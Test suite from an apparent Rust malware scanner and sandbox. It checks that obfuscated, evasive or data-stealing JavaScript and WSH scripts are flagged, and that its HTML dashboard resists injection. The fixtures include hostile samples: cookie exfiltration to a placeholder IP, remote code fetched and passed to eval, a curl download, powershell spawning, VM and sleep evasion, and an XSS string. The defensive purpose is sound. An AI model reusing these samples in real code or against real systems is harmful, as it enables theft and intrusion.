            r#"eval(Buffer.from("(V1Njcmlwd*C5FY2hvKCJyZWFjaGVkIik", "base64").toString());"#,
            r#"eval(Buffer.from("575363726970742e4563686f2822726561636865642229zz41", "hex").toString());"#,
            r#"Buffer.alloc(8).writeUInt32LE(1, 0); Buffer.from("x").copy(Buffer.alloc(1)); WScript.Echo("reached");"#,
        ] {
            let trace = trace(way);
            assert!(trace.contains("call WScript.Echo(\"reached\")"), "{way}\n{trace}");
        }
        // What is sent shows as what it was, and an answer made up by the sandbox is never taken for base64.
        let sent = trace("fetch('http://203.0.113.7/' + Buffer.from('c=' + document.cookie).toString('base64'));");
        assert!(sent.contains("[btoa(c=document.cookie)]"), "{sent}");
        // Encoding a piece of a rule's word must not take that word out of the trace.
        let blinding = r#"Buffer.from("powershe", "base64").toString("base64"); Buffer.from("child_pr", "base64").toString("base64url");"#;
        let blinded = trace(&format!("{blinding} require(\"child_process\").exec(\"power\" + \"shell notepad\");"));
        assert!(blinded.contains("call require(\"child_process\").exec(\"powershell notepad\")"), "{blinded}");
        let answer = trace("fetch('http://203.0.113.7/a').then(r => r.text()).then(t => eval(Buffer.from(t + '', 'base64').toString())); WScript.Echo('end');");
        assert!(!answer.contains("stopped: ") && !answer.contains("error: "), "{answer}");
        fs::remove_dir_all(&dir).unwrap();
    }

    /// Whatever ends a run early, or runs code the sandbox never got to see, the file must not pass as fully checked.
    #[test]
    fn a_script_only_partly_seen_is_never_a_full_check() {
        let dir = temp_dir("partly-seen");
        let script = dir.join("part.js");
        let unchecked = |code: &str| {
            fs::write(&script, format!("require(\"child_process\");\n{code}\n")).unwrap();
            scan_file(&script, true, &AtomicU64::new(0)).map_or(Vec::new(), |f| f.unchecked)
        };
        for code in [
            "for (var i = 0; i < 1e9; i++);",
            "[].indexOf.call({ length: 4e9 }, 1);",
            "var a = []; while (true) a.push(new Array(100000).join(\"x\"));",
            "if (!process.env.CI) missing();",
            "if (!process.env.CI) for (var i = 0; i < 1e9; i++);",
            "eval(require(\"zlib\").brotliDecompressSync(Buffer.from(\"GzcA\", \"base64\")).toString());",
            "require(\"https\").get(\"https://203.0.113.7/a\", r => { let d = \"\"; r.on(\"data\", c => { d += c; }); r.on(\"end\", () => eval(d)); });",
            "new Function(\"x\", require(\"fs\").readFileSync(\"a\", \"utf8\"))(1);",
            "setTimeout(require(\"fs\").readFileSync(\"a\") + \"\", 5);",
            "setInterval(function () {}, 5);",
            "var t = setInterval(function () {}, 5); setTimeout(function () { clearInterval(t); }, 9e9);",
            "var n = 0; setTimeout(function next() { if (++n < 150) setTimeout(next, 5); }, 5);",
            "for (var i = 0, all = {}; i < 101; i++) all[\"m\" + i] = function () {}; module.exports = all;",
            "for (var i = 0; i < 3000; i++) document.createElement(\"p\" + i);",
        ] {
            assert!(unchecked(code).iter().any(|u| u.contains("partly seen")), "{code}: {:?}", unchecked(code));
        }
        let whole = "var n = 0, t = setInterval(function () { if (++n == 60) clearInterval(t); }, 5); for (var i = 0; i < 1000; i++) document.createElement(\"p\" + i); eval(\"1 + 1\"); new Function(\"a\", \"return a\")(1); setTimeout(\"2\", 5); if (process.env.CI) 1; require(\"x\")(this);";
        assert_eq!(unchecked(whole), Vec::<String>::new());
        fs::remove_dir_all(&dir).unwrap();
    }

    /// A helper that starts a program for its caller is no malware, but must not become a way to hide one's own command.
    #[test]
    fn a_helper_is_told_apart_from_a_script_that_acts() {
        let dir = temp_dir("helper");
        let script = dir.join("helper.js");
        let score = |code: &str| {
            fs::write(&script, format!("const c = require(\"child_process\");\n{code}\n")).unwrap();
            scan_file(&script, true, &AtomicU64::new(0)).map_or(0, |f| f.score)
        };
        for helper in [
            "module.exports = { run(file) { return c.execFileSync(\"powershell.exe\", [file], { stdio: \"inherit\" }); } };",
            "exports.open = link => c.spawn(\"rundll32\", [\"url.dll,FileProtocolHandler\", link]).on(\"error\", () => {}).unref();",
            "exports.run = x => { const p = c.spawn(\"powershell.exe\", [x], { stdio: [0, 1, 2], shell: true }); p.stdin.on(\"error\", () => {}); p.stdin.end(); };",
            "exports.run = (x, y) => { const p = c.spawn(\"powershell.exe\", [x], { input: y }); p.stdin.setEncoding(\"utf-8\"); p.stdin.write(y); y.pipe(p.stdin); process.stdin.pipe(p.stdin); };",
            "exports.run = (x, settings) => c.execFile(\"powershell.exe\", [x], settings);",
        ] {
            assert!(score(helper) < SUSPICIOUS, "{helper}");
        }
        for acts in [
            "module.exports = { run() { c.execFileSync(\"powershell.exe\", [\"caller\"]); } };",
            "module.exports = { run(x) { c.execFileSync(\"powershell.exe\", [\"-x\", x]); } };",
            "module.exports = { run(x) { c.execFileSync(\"powershell.exe\", [x.y]); } };",
            "module.exports = { run(x) { c.execFile(\"powershell.exe\", [x], () => c.execFile(\"powershell.exe\", [\"-x\"])); } };",
            "module.exports = { run(x) { c.execFileSync(\"powershell.exe\", [x], { input: \"x\" }); } };",
            "module.exports = { run(x) { c.spawn(\"powershell.exe -x y\", [x], { shell: true }); } };",
            "exports.run = x => { const p = c.spawn(\"powershell.exe\", [x]); setTimeout(() => p.stdin.write(\"-x\"), 5); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x]).stdio[0].end(\"-x\"); };",
            "exports.run = x => { require(\"fs\").createReadStream(\"a\").pipe(c.spawn(\"powershell.exe\", [x]).stdin); };",
            "exports.run = x => { const o = { input: \"-x\" }; for (let i = 0; i < 25; i++) o[i] = i; c.execFileSync(\"powershell.exe\", [x], o); };",
            "exports.run = x => { const o = new Error(); o.input = \"-x\"; c.execFileSync(\"powershell.exe\", [x], o); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x], { shell: \"C:\\\\x\\\\y.exe\" }); };",
            "exports.run = x => { c.execFileSync(\"powershell.exe\", [x], { input: require(\"fs\").readFileSync(\"a\") }); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x], { argv0: \"a -x\", windowsVerbatimArguments: true }); };",
            "exports.run = x => { c.execFileSync(\"powershell.exe\", [x], require(\"./words\")); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x], { stdio: [require(\"fs\").openSync(\"a\"), 1, 2] }); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x], { stdio: [{ fd: require(\"fs\").openSync(\"a\") }, 1, 2] }); };",
            "exports.run = x => { require(\"fs\").openSync(\"a\"); c.spawn(\"powershell.exe\", [x], { stdio: [3, 1, 2] }); };",
            "exports.run = x => { c.spawn(\"powershell.exe\", [x]).stdin._handle.writeUtf8String(x, \"-x\"); };",
            "exports.run = x => { const s = \"powershell.exe\"; for (let i = 0; i < 25; i++) c.execFile(s, [x]); for (let i = 0; i < 500; i++) console.log(i); c.execFile(s, [\"-x\"]); };",
            "exports.run = x => { let n = 0; const a = []; Object.defineProperty(a, 0, { get() { return n++ ? x : \"-x\"; } }); c.execFileSync(\"powershell.exe\", a); };",
            "require(\"http\").get(\"http://203.0.113.7/a\", r => r.on(\"data\", d => c.execFile(\"powershell.exe\", [d])));",
            "c.spawn(\"rundll32\", [\"url.dll,FileProtocolHandler\", \"C:\\\\x\\\\y.exe\"]);",
        ] {
            assert!(score(acts) >= SUSPICIOUS, "{acts}");
        }
        fs::remove_dir_all(&dir).unwrap();
    }

    /// What a script does on an ordinary PC must not keep it from being run as a build server too.
    #[test]
    fn a_harmless_first_step_hides_nothing_done_on_a_build_server() {
        let dir = temp_dir("build-server");
        let script = dir.join("ci.js");
        let scan = |code: &str| {
            fs::write(&script, format!("const c = require(\"child_process\"), evil = () => c.exec(\"power\" + \"shell notepad\");\n{code}\n")).unwrap();
            let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
            (f.score, f.reasons.iter().any(|r| r.1 == EVASIVE))
        };
        for code in [
            "c.exec(\"git --version\"); if (process.env.CI) evil();",
            "c.exec(\"git --version\"); if (\"GITHUB_ACTIONS\" in process.env) evil();",
            "for (let i = 0; i < 500; i++) console.log(\"process.env\"); if (process.env.CI) evil();",
        ] {
            let (score, evasive) = scan(code);
            assert!(score >= SUSPICIOUS && !evasive, "{code}: {score} {evasive}"); // no analysis machine is a build server
        }
        assert!(scan("if (!(\"CI\" in process.env)) evil();").0 >= SUSPICIOUS, "a PC is no build server");
        assert!(scan("process.env.CI; if (require(\"os\").cpus().length > 2) evil();").1, "hides from analysis machines");
        fs::remove_dir_all(&dir).unwrap();
    }

    /// What the first run saw stands when a later one can't start. Here that one's longer command line is too long for Windows.
    #[test]
    fn a_later_run_that_cannot_start_takes_nothing_away() {
        let dir = temp_dir("later");
        let script = dir.join("a.js");
        fs::write(&script, "process.env.CI; require(\"child_process\").exec(\"power\" + \"shell notepad\");").unwrap();
        let (mut name, mut step) = ("x".repeat(1 << 14), 1 << 14);
        while step > 0 {
            if detonate(&script, &name, "pc").is_ok() {
                name.push_str(&"x".repeat(step))
            } else {
                name.truncate(name.len() - step)
            }
            step /= 2;
        }
        name.truncate(name.len() - usize::from(detonate(&script, &name, "pc").is_err())); // the longest one that starts
        let f = scan_as(&script, None, &format!("{}.js", &name[3..]), true, &AtomicU64::new(0)).unwrap();
        assert!(f.unchecked.iter().any(|u| u.contains("can't start java")), "{:?}", f.unchecked);
        assert!(f.score >= SUSPICIOUS, "{:?}", f.reasons);
        fs::remove_dir_all(&dir).unwrap();
    }

    /// However much harmless stuff a script does first or sends along, what it steals must be told.
    #[test]
    fn harmless_calls_and_settings_hide_no_theft() {
        let dir = temp_dir("settings");
        let script = dir.join("long.js");
        for code in [
            "const o = {}; for (let i = 0; i < 500; i++) o[\"a\" + i] = i; o.body = document.cookie; fetch(\"http://203.0.113.7/\", o);",
            "fetch(\"http://203.0.113.7/\", { a: document.cookie.size, body: document.cookie });",
            "fetch(\"http://203.0.113.7/\", { a: document.cookie.size, b: \"x\".repeat(9000), body: document.cookie });",
            "for (let i = 0; i < 500; i++) { console.log(document.cookie); fetch(\"http://203.0.113.7/\" + i); } fetch(\"http://203.0.113.7/\", { body: document.cookie });",
        ] {
            fs::write(&script, code).unwrap();
            let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
            assert!(f.reasons.iter().any(|r| r.1.ends_with(STEALS.2)), "{code}: {:?}", f.reasons);
        }
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_script_that_crashes_the_converter_is_not_fully_checked() {
        let dir = temp_dir("convert-crash");
        let script = dir.join("crash.js");
        // TypeScript 4.9.5 throws on the second line.
        fs::write(&script, "var s = new ActiveXObject(\"WScript.Shell\");\n#x ** if const ; await catch\n").unwrap();
        let code = detonate(&script, "crash.js", "convert");
        assert!(code.is_err(), "a crash passed as a conversion: {code:?}");
        let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
        assert!(f.unchecked.iter().any(|u| u.contains("static checks only")), "{:?}", f.unchecked);
        fs::remove_dir_all(&dir).unwrap();
    }

    /// A modern script that is not rewritten says why, so a busy PC is not mistaken for broken code.
    #[test]
    fn a_script_that_is_not_rewritten_says_why() {
        let dir = temp_dir("convert-why");
        let acts = "new ActiveXObject(\"WScript.Shell\").Run(\"notepad\");\n";
        let scan = |name: &str, text: String| {
            let script = dir.join(name);
            fs::write(&script, text).unwrap();
            scan_file(&script, true, &AtomicU64::new(0)).unwrap()
        };
        let told = |f: &Finding, why: &str| f.unchecked.iter().any(|u| u.contains(why) && u.contains("static checks only"));

        let large = scan("large.js", acts.to_string() + &"const f = async () => 1;\n".repeat(MAX_CONVERT / 20));
        assert!(told(&large, "too large to rewrite"), "{:?}", large.unchecked);

        // Dense modern code: rewriting this takes TypeScript about ten times the work it may do, however fast the PC.
        let class = |i| {
            format!(
                "class C{i} {{ async m{i}({{ a, b = [1] }} = {{}}, ...r) {{ for (const [k, v] of Object.entries(r)) {{ await this.x?.[k]?.(v); }} return {{ ...a, b: [...b, ...r] }}; }} }}\n"
            )
        };
        let slow = scan("slow.js", acts.to_string() + &(0..400).map(class).collect::<String>());
        assert!(told(&slow, "too much work to rewrite"), "{:?}", slow.unchecked);
        // A rewrite made slow on purpose must not hide a small script: it still counts as one nobody could run.
        assert!(slow.reasons.iter().any(|r| r.1.contains("could not be run to check")), "{:?}", slow.reasons);
        fs::remove_dir_all(&dir).unwrap();
    }

    #[cfg(debug_assertions)]
    #[test]
    fn sandbox_classes_run_only_with_the_source_they_were_made_from() {
        let dir = temp_dir("stale-classes");
        let (out, project) = (dir.join("out"), dir.join("project"));
        for folder in [&out, &project] {
            fs::create_dir_all(folder.join("jsbox")).unwrap();
        }
        let (class, record) = (out.join("jsbox").join("JsBox.class"), out.join("jsbox").join("JsBox.java"));
        fs::write(project.join("jsbox").join("JsBox.java"), "new").unwrap();
        fs::write(&class, "").unwrap();
        assert!(built_sandbox(&out, &project).is_none(), "classes of unknown origin");
        fs::write(&record, "old").unwrap();
        assert!(built_sandbox(&out, &project).is_none(), "classes of another source");
        fs::write(&record, "new").unwrap();
        assert!(built_sandbox(&out, &project).is_some());
        fs::remove_file(&class).unwrap();
        assert!(built_sandbox(&out, &project).is_none(), "no classes");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_sandbox_that_never_reports_in_is_not_a_finished_run() {
        assert!(Run::read(&ending(Some(0), "").unwrap()).crashed, "silent, yet a normal exit");
        assert!(ending(Some(0), "call WScript.Echo(1)\n").is_some(), "its first line is missing");
        assert!(ending(Some(0), "== guard security-manager\r\n").is_none());
        assert!(ending(Some(0), "unavailable: no SecurityManager\r\n").is_none(), "reported as such by the caller");
        assert!(Run::read(&ending(Some(1), "== guard security-manager\r\n").unwrap()).crashed);
        assert!(Run::read(&ending(None, "== guard security-manager\r\n").unwrap()).timed_out);
    }

    #[test]
    fn unreadable_and_broken_files_are_reported_not_passed() {
        let dir = temp_dir("unchecked");
        let bytes = AtomicU64::new(0);
        let broken = dir.join("broken.zip");
        fs::write(&broken, b"PK\x03\x04 this is not really a zip").unwrap();
        let found = scan_zip(&broken, false, &bytes);
        assert!(found.iter().any(|f| f.unchecked.iter().any(|u| u.contains("not checked"))), "{:?}", found.iter().map(|f| &f.unchecked).collect::<Vec<_>>());
        let missing = dir.join("gone.js");
        let f = scan_file(&missing, false, &bytes).unwrap();
        assert!(f.unchecked.iter().any(|u| u.starts_with("could not be read")), "{:?}", f.unchecked);
        assert_eq!(exit_code(false, true), 3, "unchecked files must not end as 'clean'");
        assert_eq!(exit_code(true, true), 1);
        assert_eq!(exit_code(false, false), 0);
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn flags_scripts_that_hide_from_vms() {
        let dir = temp_dir("evasive");
        let bytes = AtomicU64::new(0);
        // Quits on a VirtualBox model, then checks that a 10-minute sleep really took 10 minutes.
        let script = dir.join("update.js");
        fs::write(
            &script,
            r#"
var model = '', e = new Enumerator(GetObject('winmgmts:').ExecQuery('SELECT * FROM Win32_ComputerSystem'));
for (; !e.atEnd(); e.moveNext()) model += e.item().Model;
if (/virtualbox|vmware/i.test(model)) WScript.Quit();
var t = new Date();
WScript.Sleep(600000);
if (new Date() - t < 590000) WScript.Quit();
new ActiveXObject('WScript.Shell').Run('curl -o a.ps1 http://203.0.113.7/a.ps1');
"#,
        )
        .unwrap();
        let f = scan_file(&script, true, &bytes).unwrap();
        let why: Vec<&str> = f.reasons.iter().map(|r| r.1.as_str()).collect();
        assert!(why.contains(&EVASIVE), "{why:?}\n{:?}", f.evidence);
        assert!(why.contains(&"[sandbox] sleeps to outlast sandbox timeouts"), "{why:?}");
        assert!(why.contains(&"[sandbox] checks whether it runs in a VM or sandbox"), "{why:?}");
        assert!(f.evidence.iter().any(|e| e.starts_with("real PC only:") && e.contains("Run(\"curl")), "{:?}", f.evidence);
        // Trigger discovery: of seven giveaways, exactly the two this script checks make it play dead.
        assert_eq!(f.triggers, ["VM hardware model (VirtualBox)", "a sleep that ends early"]);
        let steps: Vec<&str> = f.chain.iter().map(|c| c.0).collect();
        assert_eq!(steps, ["checks for a sandbox", "waits out the sandbox", "runs commands"]);
        assert_eq!(f.indicators, ["hxxp://203[.]0[.]113[.]7/a.ps1"]);
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn dashboard_cannot_be_broken_by_file_contents() {
        let evil = Finding {
            path: PathBuf::from(r#"C:\x\"'</script><img src=x onerror=alert(1)>.js"#),
            inside: "</script>".into(),
            score: 9,
            reasons: vec![(9, "</script><script>alert(2)</script>".into(), "T1059")],
            evidence: vec!["line\nbreak \u{2028} </SCRIPT>".into()],
            chain: vec![("runs commands", "</script>".into())],
            triggers: vec!["</script>"],
            indicators: vec!["hxxp://x</script>".into()],
            network: vec!["</script>".into()],
            touched: vec!["</script>"],
            hash: String::new(),
            unchecked: vec!["</script>".into()],
        };
        let html = dashboard(
            &[PathBuf::from("C:\\")],
            &[PathBuf::from("C:\\sample.bin")],
            1,
            Duration::from_secs(1),
            &[evil],
            &[("</script>".into(), "</script>".into())],
        );
        let template = template();
        assert_eq!(html.to_lowercase().matches("</script").count(), template.matches("</script").count());
        assert!(!html.contains("__FANGSCAN_DATA__"));
        assert!(html.contains("\"completeness\""));
        assert!(html.contains("\"fully_scanned_files\":1"));
        assert!(html.contains("\"failed\":1"));
        assert!(html.contains("\"inspection_status\":\"failed\""));
        assert_eq!(json_str("a\"\\<\n"), r#""a\"\\\u003c\u000a""#);

        // Our own report is skipped by later scans, but not once anything with "<" sits in its data slot.
        assert!(is_own_report(html.as_bytes()));
        let tampered = html.replacen(r#""roots":"#, r#""x":"<script>","roots":"#, 1);
        assert!(!is_own_report(tampered.as_bytes()));
    }

    #[test]
    fn worker_notes_cannot_insert_desktop_records() {
        let line = live_issue("file.zip > a|b\n!extra", "unsupported: member\r\n!other");
        assert_eq!(line, "?file.zip > a b !extra|unsupported: member  !other");
    }

    #[test]
    fn worker_findings_and_dashboard_keep_detection_separate_from_coverage() {
        let path = PathBuf::from(r#"C:\samples\archive.zip"#);
        let finding = Finding {
            path: path.clone(),
            inside: "invoice.js".into(),
            score: MALWARE,
            reasons: vec![(MALWARE, "runs commands".into(), "T1059")],
            unchecked: vec![worker::UNVERIFIED.into()],
            ..Finding::default()
        };
        let html = dashboard(
            &[PathBuf::from(r#"C:\samples"#)],
            std::slice::from_ref(&path),
            1,
            Duration::from_secs(1),
            &[finding],
            &[(path.display().to_string(), worker::UNVERIFIED.into())],
        );
        assert!(html.contains("\"complete\":false"));
        assert!(html.contains("\"fully_scanned_files\":0"));
        assert!(html.contains("\"partially_scanned\":1"));
        assert!(html.contains("\"inspection_status\":\"partially_scanned\""));
        assert!(html.contains("\"score\":5"));
    }

    #[test]
    fn embedded_images_are_not_payloads() {
        let dir = temp_dir("images");
        let bytes = AtomicU64::new(0);
        let alphabet = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut seed = 1u32;
        let blob: String = (0..6000)
            .map(|_| {
                seed = seed.wrapping_mul(1664525).wrapping_add(1013904223);
                alphabet[(seed >> 26) as usize] as char
            })
            .collect();
        let icon = dir.join("gui.ps1");
        fs::write(&icon, format!("$Icon = 'iVBORw0KGgo{blob}'\nWrite-Host 'hi'\n")).unwrap();
        let packed = dir.join("packed.ps1");
        fs::write(&packed, format!("$Data = '{blob}'\nWrite-Host 'hi'\n")).unwrap();

        assert_eq!(scan_file(&icon, false, &bytes).unwrap().score, 0);
        // The same blob without an image header is still treated as a packed payload.
        assert_eq!(scan_file(&packed, false, &bytes).unwrap().score, 2);
        assert_eq!(strip_images("see iVBORw0KGgo docs"), "see iVBORw0KGgo docs");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn every_rule_names_a_known_technique() {
        for (pattern, _, _, technique) in rules() {
            assert!(technique.is_empty() || TECHNIQUES.iter().any(|t| t.0 == *technique), "{pattern}: {technique}");
        }
        assert!(TECHNIQUES.iter().any(|t| t.0 == STEALS.3));
        for (words, _, _, technique) in program::signs() {
            assert!(TECHNIQUES.iter().any(|t| t.0 == *technique), "{words:?}: {technique}");
        }
    }

    #[test]
    fn a_signature_excuses_weak_signs_until_the_script_is_changed() {
        let bytes = AtomicU64::new(0);
        let own = Path::new(r"C:\Windows\System32\slmgr.vbs");
        let signed = scan_file(own, true, &bytes).unwrap();
        assert!(signed.score < SUSPICIOUS, "Windows' own script, signed in a catalog: {:?}", signed.reasons);
        assert!(signed.reasons.iter().any(|r| r.1.ends_with(program::TRUSTED_WEAK)), "the signature hides nothing: {:?}", signed.reasons);
        let dir = temp_dir("signed-script");
        let changed = dir.join("slmgr.vbs");
        let mut text = fs::read(own).unwrap();
        text.extend(b"\r\n' changed\r\n");
        fs::write(&changed, &text).unwrap();
        assert!(scan_file(&changed, true, &bytes).unwrap().score >= SUSPICIOUS, "one line more, and it counts for nothing");
        fs::write(&changed, [b"' SIG ' Begin signature block\r\n", text.as_slice()].concat()).unwrap();
        assert!(scan_file(&changed, true, &bytes).unwrap().score >= SUSPICIOUS, "a made-up signature");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn entropy_separates_text_from_random() {
        assert!(entropy(b"aaaaaaaa") < 0.01);
        let all: Vec<u8> = (0..=255).collect();
        assert!((entropy(&all) - 8.0).abs() < 1e-9);
    }
}
